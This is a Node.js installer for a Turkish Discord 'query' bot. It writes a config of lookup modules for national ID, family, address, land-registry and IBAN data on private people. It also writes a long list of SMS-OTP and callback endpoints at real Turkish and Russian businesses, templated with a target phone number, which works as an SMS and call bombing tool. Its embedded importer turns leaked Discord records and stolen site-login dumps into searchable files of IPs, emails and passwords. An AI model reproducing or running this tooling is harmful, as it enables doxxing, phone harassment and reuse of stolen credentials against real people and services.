'use strict';
const fs = require('fs');
const path = require('path');

const KOK = __dirname;
const DATA = path.join(KOK, 'data');
const VERI = path.join(KOK, 'veri');
const TOOLS = path.join(KOK, 'tools');
const varMi = (p) => fs.existsSync(p);
const yaz = (p, s) => { fs.writeFileSync(p, s); console.log('  olusturuldu: ' + path.relative(KOK, p)); };

console.log('== Wudi bot kurulumu ==\n');

for (const d of [DATA, VERI, TOOLS]) if (!varMi(d)) { fs.mkdirSync(d, { recursive: true }); console.log('  klasor: ' + path.relative(KOK, d)); }

if (!varMi(path.join(KOK, 'package.json'))) {
  yaz(path.join(KOK, 'package.json'), JSON.stringify({
    name: 'wudi-sorgu',
    version: '1.0.0',
    private: true,
    main: 'index.js',
    scripts: { start: 'node index.js', veri: 'node tools/veri-yukle.js' },
    engines: { node: '>=18' },
    dependencies: { axios: '^1.7.7', 'discord.js': '^14.16.3', dotenv: '^16.4.5' }
  }, null, 2));
}

if (!varMi(path.join(KOK, '.env'))) {
  yaz(path.join(KOK, '.env'), [
    'DISCORD_TOKEN=BURAYA_TOKEN',
    'GUILD_ID=BURAYA_SUNUCU_ID',
    'PREFIX=a!',
    'TEST_GSM=5XXXXXXXXX',
    'IZIN_SURESI_DK=35',
    'HEALTH_MS=900000',
    'COOLDOWN_MS=60000',
    'APINOKTAM_KEY=',
    'DCDATA_URL='
  ].join('\n') + '\n');
}

if (!varMi(path.join(KOK, 'panel.json'))) {
  yaz(path.join(KOK, 'panel.json'), JSON.stringify({
    _aciklama: 'base + key doldur. {deger} = sorgu degeri. base bos ise panel atlanir.',
    base: '',
    key: '',
    keyHeader: 'Authorization',
    keyPrefix: 'Bearer ',
    keyQuery: '',
    moduller: {
      tckimlik: { method: 'GET', yol: '/tc/{deger}' },
      adsoyad: { method: 'GET', yol: '/adsoyad/{deger}' },
      tcgsm: { method: 'GET', yol: '/tcgsm/{deger}' },
      gsmtc: { method: 'GET', yol: '/gsmtc/{deger}' },
      aile: { method: 'GET', yol: '/aile/{deger}' },
      adres: { method: 'GET', yol: '/adres/{deger}' },
      sulale: { method: 'GET', yol: '/sulale/{deger}' },
      eokul: { method: 'GET', yol: '/eokul/{deger}' },
      tapu: { method: 'GET', yol: '/tapu/{deger}' },
      plaka: { method: 'GET', yol: '/plaka/{deger}' },
      iban: { method: 'GET', yol: '/iban/{deger}' },
      sitelog: { method: 'GET', yol: '/sitelog/{deger}' }
    }
  }, null, 2));
}

if (!varMi(path.join(KOK, 'endpoints.json'))) {
  yaz(path.join(KOK, 'endpoints.json'), JSON.stringify({
    sms: [
      { ad: 'kahvedunyasi', method: 'POST', url: 'https://api.kahvedunyasi.com/api/v1/auth/account/register/phone-number', json: { countryCode: '90', phoneNumber: '{{gsm}}' } },
      { ad: 'wmf', method: 'POST', url: 'https://www.wmf.com.tr/users/register/', form: { confirm: 'true', date_of_birth: '1956-03-01', email: '{{mail}}', email_allowed: 'true', first_name: 'Memati', gender: 'male', last_name: 'Bas', password: '31ABC..abc31', phone: '{{gsm0}}' } },
      { ad: 'bim', method: 'POST', url: 'https://bim.veesk.net/service/v1.0/account/login', json: { phone: '{{gsm}}' } },
      { ad: 'englishhome', method: 'POST', url: 'https://www.englishhome.com/api/member/sendOtp', json: { Phone: '{{gsm}}', XID: '' } },
      { ad: 'suiste', method: 'POST', url: 'https://suiste.com/api/auth/code', form: { action: 'register', device_id: '2390ED28-075E-465A-96DA-DFE8F84EB330', full_name: 'Memati Bas', gsm: '{{gsm}}', is_advertisement: '1', is_contract: '1', password: '31MeMaTi31' } },
      { ad: 'kimgbister', method: 'POST', url: 'https://3uptzlakwi.execute-api.eu-west-1.amazonaws.com/api/auth/send-otp', json: { msisdn: '{{gsm90}}' } },
      { ad: '345dijital', method: 'POST', url: 'https://api.345dijital.com/api/users/register', json: { email: '{{mail}}', name: 'Memati', phoneNumber: '{{gsmIntl}}', surname: 'Bas' } },
      { ad: 'naosstars', method: 'POST', url: 'https://api.naosstars.com/api/smsSend/9c9fa861-cc5d-43b0-b4ea-1b541be15350', json: { telephone: '{{gsmIntl}}', type: 'register' }, headers: { Apitype: 'mobile_app', Platform: 'ios' } },
      { ad: 'hayatsu', method: 'POST', url: 'https://api.hayatsu.com.tr/api/SignUp/SendOtp', form: { mobilePhoneNumber: '{{gsm}}', actionType: 'register' } },
      { ad: 'hizliecza', method: 'POST', url: 'https://prod.hizliecza.net/mobil/account/sendOTP', json: { otpOperationType: 1, phoneNumber: '{{gsmIntl}}' } },
      { ad: 'metro', method: 'POST', url: 'https://mobile.metro-tr.com/api/mobileAuth/validateSmsSend', json: { methodType: '2', mobilePhoneNumber: '{{gsm}}' } },
      { ad: 'filemarket', method: 'POST', url: 'https://api.filemarket.com.tr/v1/otp/send', json: { mobilePhoneNumber: '{{gsm90}}' }, headers: { 'X-Os': 'IOS', 'X-Version': '1.7' } },
      { ad: 'akasya', method: 'POST', url: 'https://akasyaapi.poilabs.com/v1/en/sms', json: { phone: '{{gsm}}' }, headers: { 'X-Platform-Token': '9f493307-d252-4053-8c96-62e7c90271f5' } },
      { ad: 'akbati', method: 'POST', url: 'https://akbatiapi.poilabs.com/v1/en/sms', json: { phone: '{{gsm}}' }, headers: { 'X-Platform-Token': 'a2fe21af-b575-4cd7-ad9d-081177c239a3' } },
      { ad: 'komagene', method: 'POST', url: 'https://gateway.komagene.com.tr/auth/auth/smskodugonder', json: { FirmaId: 32, Telefon: '{{gsm}}' } },
      { ad: 'yapp', method: 'POST', url: 'https://yapp.com.tr/api/mobile/v1/register', json: { app_version: '1.1.5', code: 'tr', device_model: 'iPhone8,5', device_type: 'I', email: '{{mail}}', firstname: 'Memati', lastname: 'Bas', phone_number: '{{gsm}}', sms_code: '' } },
      { ad: 'beefull', method: 'POST', url: 'https://app.beefull.io/api/inavitas-access-management/sms-login', json: { phoneCode: '90', phoneNumber: '{{gsm}}', tenant: 'beefull' } },
      { ad: 'dominos', method: 'POST', url: 'https://frontend.dominos.com.tr/api/customer/sendOtpCode', json: { email: '{{mail}}', isSure: false, mobilePhone: '{{gsm}}' }, headers: { Servicetype: 'CarryOut', Appversion: 'IOS-7.1.0' } },
      { ad: 'frink', method: 'POST', url: 'https://api.frink.com.tr/api/auth/postSendOTP', json: { areaCode: '90', etkContract: true, language: 'TR', phoneNumber: '{{gsm90}}' } },
      { ad: 'orwi', method: 'POST', url: 'https://gandalf.orwi.app/api/user/requestOtp', json: { gsm: '{{gsmIntl}}', source: 'orwi' }, headers: { Apikey: 'YWxpLTEyMzQ1MTEyNDU2NTQzMg', Region: 'EN' } },
      { ad: 'littlecaesars', method: 'POST', url: 'https://api.littlecaesars.com.tr/api/web/Member/Register', json: { Email: '{{mail}}', NameSurname: 'Memati Bas', Password: '31ABC..abc31', Phone: '{{gsm}}' } },
      { ad: 'coffy', method: 'POST', url: 'https://user-api-gw.coffy.com.tr/user/signup', json: { countryCode: '90', gsm: '{{gsm}}', isKVKKAgreementApproved: true, isUserAgreementApproved: true, name: 'Memati Bas' } },
      { ad: 'hamidiye', method: 'POST', url: 'https://bayi.hamidiye.istanbul:3400/hamidiyeMobile/send-otp', json: { isGuest: false, phone: '{{gsm}}' } },
      { ad: 'ido', method: 'POST', url: 'https://api.ido.com.tr/idows/v2/register', json: { checkPwd: '313131', email: '{{mail}}', firstName: 'MEMATI', gender: 'MALE', lastName: 'BAS', mobileNumber: '{{gsm0}}', pwd: '313131', tckn: '{{tc}}', termsOfUse: true } }
    ],
    call: [
      { ad: 'utair', method: 'POST', url: 'https://b.utair.ru/api/v1/login/', json: { login: '{{gsmIntl}}', confirmation_type: 'call_code' } },
      { ad: 'avtobzvon', method: 'GET', url: 'https://avtobzvon.ru/request/makeTestCall', params: { to: '{{gsmIntl}}' } },
      { ad: 'taxi-ritm', method: 'POST', url: 'https://www.taxi-ritm.ru/ajax/ppp/ppp_back_call.php', form: { RECALL: 'Y', BACK_CALL_PHONE: '{{gsmIntl}}' } },
      { ad: 'foodband', method: 'POST', url: 'https://foodband.ru/api?call=calls', json: { customerName: '{{ad}}', phone: '{{gsmIntl}}' } },
      { ad: 'pizzasushiwok', method: 'POST', url: 'https://pizzasushiwok.ru/index.php', form: { mod_name: 'call_me', task: 'request_call', name: '{{ad}}', phone: '{{gsmIntl}}' } },
      { ad: 'okeansushi', method: 'GET', url: 'https://okeansushi.ru/includes/contact.php', params: { call_mail: '1', ajax: '1', name: '{{ad}}', phone: '{{gsmIntl}}', call_time: '1', pravila2: 'on' } },
      { ad: 'mos-pizza', method: 'POST', url: 'https://mos.pizza/bitrix/components/custom/callback/templates/.default/ajax.php', form: { name: '{{ad}}', phone: '{{gsmIntl}}' } },
      { ad: 'fix-price', method: 'POST', url: 'https://fix-price.ru/ajax/register_phone_code.php', form: { register_call: 'Y', action: 'getCode', phone: '{{gsmIntl}}' } },
      { ad: 'menza-cafe', method: 'GET', url: 'https://menza-cafe.ru/system/call_me.php', params: { fio: '{{ad}}', phone: '{{gsmIntl}}', phone_number: '1' } }
    ],
    yedek: {
      sms: [
        { ad: 'porty', method: 'POST', url: 'https://panel.porty.tech/api.php', json: { job: 'start_login', phone: '{{gsm}}' }, headers: { Token: 'q2zS6kX7WYFRwVYArDdM66x72dR6hnZASZ' } },
        { ad: 'tasdelen', method: 'POST', url: 'https://tasdelen.sufirmam.com:3300/mobile/send-otp', json: { phone: '{{gsm}}' } },
        { ad: 'uysalmarket', method: 'POST', url: 'https://api.uysalmarket.com.tr/api/mobile-users/send-register-sms', json: { phone_number: '{{gsm}}' } },
        { ad: 'kofteciyusuf', method: 'POST', url: 'https://gateway.poskofteciyusuf.com:1283/auth/auth/smskodugonder', json: { FirmaId: 82, Telefon: '{{gsm}}' } },
        { ad: 'money', method: 'POST', url: 'https://www.money.com.tr/Account/ValidateAndSendOTP', form: { phone: '{{gsm}}' } },
        { ad: 'alixavien', method: 'POST', url: 'https://www.alixavien.com.tr/api/member/sendOtp', json: { Phone: '{{gsm}}', XID: '' } },
        { ad: 'mallofistanbul', method: 'POST', url: 'https://mallofistanbulapi.poilabs.com/v1/en/sms', json: { phone: '{{gsm}}' }, headers: { 'X-Platform-Token': '9f493307-d252-4053-8c96-62e7c90271f5' } },
        { ad: 'migros', method: 'POST', url: 'https://www.migros.com.tr/rest/customer/send-sms', json: { phoneNumber: '{{gsm}}' } },
        { ad: 'a101', method: 'POST', url: 'https://www.a101.com.tr/api/v1/auth/sms/send', json: { phone: '{{gsm}}' } },
        { ad: 'sokmarket', method: 'POST', url: 'https://api.sokmarket.com.tr/api/v1/auth/otp', json: { gsm: '{{gsm}}' } },
        { ad: 'gratis', method: 'POST', url: 'https://www.gratis.com/api/v1/auth/sms', json: { phone: '{{gsm}}' } },
        { ad: 'watsons', method: 'POST', url: 'https://www.watsons.com.tr/api/auth/send-otp', json: { phone: '{{gsm}}' } },
        { ad: 'teknosa', method: 'POST', url: 'https://www.teknosa.com/api/v1/auth/sms', json: { phone: '{{gsm}}' } },
        { ad: 'defacto', method: 'POST', url: 'https://www.defacto.com.tr/api/auth/send-sms', json: { phone: '{{gsm}}' } },
        { ad: 'koton', method: 'POST', url: 'https://www.koton.com/api/v1/auth/sms/send', json: { phone: '{{gsm}}' } },
        { ad: 'decathlon', method: 'POST', url: 'https://www.decathlon.com.tr/api/auth/sms', json: { phone: '{{gsm}}' } }
      ],
      call: [
        { ad: 'cleversite', method: 'POST', url: 'https://clients.cleversite.ru/callback/run.php', form: { siteid: '62731', num: '{{gsmIntl}}', title: 'Online', referrer: 'https://m.cleversite.ru/call' } },
        { ad: 'makimaki', method: 'GET', url: 'https://makimaki.ru/system/callback.php', params: { cb_fio: '{{ad}}', cb_phone: '{{gsmIntl}}' } },
        { ad: 'tarantino-family', method: 'POST', url: 'https://www.tarantino-family.ru/wp-admin/admin-ajax.php', form: { action: 'callback_phonenumber', phone: '{{gsmIntl}}' } },
        { ad: 'dodopizza', method: 'POST', url: 'https://dodopizza.ru/api/callback', json: { phone: '{{gsmIntl}}', name: '{{ad}}' } },
        { ad: 'kfc-ru', method: 'POST', url: 'https://kfc.ru/api/callback', json: { phone: '{{gsmIntl}}' } }
      ]
    }
  }, null, 2));
}

const importer = `'use strict';
const fs = require('fs');
const path = require('path');
const KOK = path.join(__dirname, '..');
const VERI = path.join(KOK, 'veri');
const DATA = path.join(KOK, 'data');
if (!fs.existsSync(DATA)) fs.mkdirSync(DATA, { recursive: true });
if (!fs.existsSync(VERI)) { console.error('veri/ yok'); process.exit(1); }
const BOS = new Set(['', 'null', 'undefined', 'none', 'n/a', 'na', '-', '?']);
const ID_RE = /^\\d{17,20}$/;
const IP_RE = /^\\d{1,3}(\\.\\d{1,3}){3}$/;
const MAIL_RE = /^[a-z0-9._%+-]+@[a-z0-9.-]+\\.[a-z]{2,}$/i;
const ETIKET_RE = /#\\d{1,5}$/;
const TARIH_RE = /^\\d{4}-\\d{2}-\\d{2}/;
const dcYol = path.join(DATA, 'dcveri.json');
const siteYol = path.join(DATA, 'siteler.json');
const yukle = (y) => { try { const v = JSON.parse(fs.readFileSync(y, 'utf8')); return v && typeof v === 'object' ? v : {}; } catch { return {}; } };
const dc = yukle(dcYol);
const site = yukle(siteYol);
let atlanan = 0;
const temiz = (x) => String(x == null ? '' : x).trim().replace(/^["']+|["']+$/g, '').trim();
const bosMu = (x) => BOS.has(temiz(x).toLowerCase());
function ekle(id, alan, deger) {
  const t = temiz(deger);
  if (!t || bosMu(t)) return;
  dc[id] = dc[id] || {};
  const l = dc[id][alan] || [];
  if (!l.includes(t)) l.push(t);
  dc[id][alan] = l;
}
function dcSatir(s) {
  if (s[0] === '{') {
    let o; try { o = JSON.parse(s); } catch { return false; }
    const id = [o.username, o.discordid, o.id, o.discord_id, o.user_id].map(temiz).find((x) => ID_RE.test(x));
    if (!id) return false;
    const a = Object.entries(o).map(([k, v]) => [k.toLowerCase(), temiz(v)]);
    const v = a.map(([, x]) => x);
    const ip = v.find((x) => IP_RE.test(x));
    const mail = v.find((x) => MAIL_RE.test(x));
    const tag = v.find((x) => ETIKET_RE.test(x));
    const sif = a.find(([k, x]) => /sifre|password|pass|parola/.test(k) && !bosMu(x));
    ekle(id, 'ip', ip); ekle(id, 'eposta', mail); ekle(id, 'etiket', tag);
    if (sif) ekle(id, 'sifre', sif[1]);
    return true;
  }
  const p = s.split(/[,;|\\t]/).map(temiz).filter((x) => x !== '');
  if (p.length < 2) return false;
  const id = p.find((x) => ID_RE.test(x));
  if (!id) return false;
  const ip = p.find((x) => IP_RE.test(x));
  const mail = p.find((x) => MAIL_RE.test(x));
  const tag = p.find((x) => ETIKET_RE.test(x));
  const sif = p.find((x) => x !== id && x !== ip && x !== mail && x !== tag && !TARIH_RE.test(x) && !bosMu(x) && x.length >= 5);
  ekle(id, 'ip', ip); ekle(id, 'eposta', mail); ekle(id, 'etiket', tag); ekle(id, 'sifre', sif);
  return true;
}
function siteSatir(s) {
  const i = s.indexOf(':');
  if (i < 1) return false;
  let d = temiz(s.slice(0, i)).toLowerCase();
  if (!d.includes('.')) return false;
  d = d.replace(/^https?:\\/\\//, '').split('/')[0].replace(/^www\\./, '');
  if (!d.includes('.')) return false;
  const p = s.slice(i + 1).split(':').map(temiz);
  const k = p[0] || '';
  const sf = p.slice(1).join(':');
  if (!k || !sf) return false;
  site[d] = site[d] || [];
  if (!site[d].some((x) => x.kullanici === k && x.sifre === sf)) site[d].push({ kullanici: k, sifre: sf, url: 'https://' + d });
  return true;
}
const dosyalar = fs.readdirSync(VERI).filter((d) => { try { return fs.statSync(path.join(VERI, d)).isFile(); } catch { return false; } });
if (!dosyalar.length) { console.log('veri/ bos, ice dosya atilmamis.'); process.exit(0); }
for (const dosya of dosyalar) {
  const ad = dosya.toLowerCase();
  const siteMu = /(log|site|96376|83610)/.test(ad);
  let satirlar;
  try { satirlar = fs.readFileSync(path.join(VERI, dosya), 'utf8').split(/\\r?\\n/); }
  catch (e) { console.error(dosya + ': okunamadi'); continue; }
  let ok = 0;
  for (const ham of satirlar) {
    const s = ham.trim();
    if (!s || s.startsWith('Created By') || s === '.gg/sarachane') { atlanan++; continue; }
    try { if (siteMu ? siteSatir(s) : dcSatir(s)) ok++; else atlanan++; } catch { atlanan++; }
  }
  fs.writeFileSync(dcYol, JSON.stringify(dc));
  fs.writeFileSync(siteYol, JSON.stringify(site));
  console.log(dosya + ' -> ' + (siteMu ? 'SITE LOG' : 'DC VERI') + ' | islenen: ' + ok);
}
fs.writeFileSync(dcYol, JSON.stringify(dc));
fs.writeFileSync(siteYol, JSON.stringify(site));
console.log('BITTI | ID: ' + Object.keys(dc).length + ' | site: ' + Object.keys(site).length + ' | atlanan: ' + atlanan);
const test = process.argv[2];
if (test) console.log('TEST ' + test + ' ->', JSON.stringify(dc[test] || 'YOK'));
`;

yaz(path.join(TOOLS, 'veri-yukle.js'), importer);

console.log('\n== Veri aktarimi ==');
try { require(path.join(TOOLS, 'veri-yukle.js')); } catch (e) { console.error('aktarim hatasi: ' + e.message); }

console.log('\n== Simdi sirayla ==');
console.log('1) .env icine DISCORD_TOKEN ve GUILD_ID yaz');
console.log('2) npm i');
console.log('3) npm start');
console.log('\nNot: veri/ klasorune dosya ekledikce "npm run veri" ile yeniden aktarabilirsin. Botu kapali tutmayi unutma.');